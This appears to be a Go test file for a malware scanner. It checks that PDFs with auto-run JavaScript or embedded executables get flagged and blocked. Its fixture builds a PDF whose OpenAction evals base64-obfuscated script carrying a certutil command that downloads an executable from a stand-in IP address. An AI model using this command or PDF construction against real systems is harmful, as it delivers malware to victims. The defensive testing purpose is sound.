package main

import (
	"bytes"
	"compress/zlib"
	"encoding/base64"
	"testing"
)

func v2TestPDFFlate(stream []byte) []byte {
	var z bytes.Buffer
	zw := zlib.NewWriter(&z)
	_, _ = zw.Write(stream)
	_ = zw.Close()
	var out bytes.Buffer
	out.WriteString("%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS 3 0 R >>\nendobj\n3 0 obj\n<< /Filter /FlateDecode /Length ")
	out.WriteString("999 >>\nstream\n")
	out.Write(z.Bytes())
	out.WriteString("\nendstream\nendobj\n%%EOF\n")
	return out.Bytes()
}
func TestV2PDFParsers(t *testing.T) {
	payload := "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"
	js := "var s = atob('" + base64.StdEncoding.EncodeToString([]byte(payload)) + "'); eval(s);"
	r := avScanBytes(t, "doc.pdf", v2TestPDFFlate([]byte(js)), nil)
	if len(r.Files) != 1 || r.Files[0].Analysis == nil || r.Files[0].Analysis.PDF == nil {
		t.Fatalf("missing PDF analysis: %+v", r.Files)
	}
	p := r.Files[0].Analysis.PDF
	if !p.JavaScript || !p.OpenAction || p.DecodedStream < 1 || !p.ObfuscatedJS {
		t.Fatalf("unexpected PDF analysis: %+v", p)
	}
	if !hasFinding(r, "PDF_OBFUSCATED_JAVASCRIPT", "doc.pdf", "decoded stream") || !r.blocked() {
		t.Fatalf("missing PDF script finding: %+v", r.Findings)
	}
	re := avScanBytes(t, "emb.pdf", v2TestPDFFlate(v2TestPE()), nil)
	if re.Files[0].Analysis == nil || re.Files[0].Analysis.PDF == nil || !hasFinding(re, "PDF_EMBEDDED_EXECUTABLE", "emb.pdf", "PE header") || !re.blocked() {
		t.Fatalf("missing PDF embedded PE finding: findings=%+v analysis=%+v", re.Findings, re.Files[0].Analysis)
	}
}
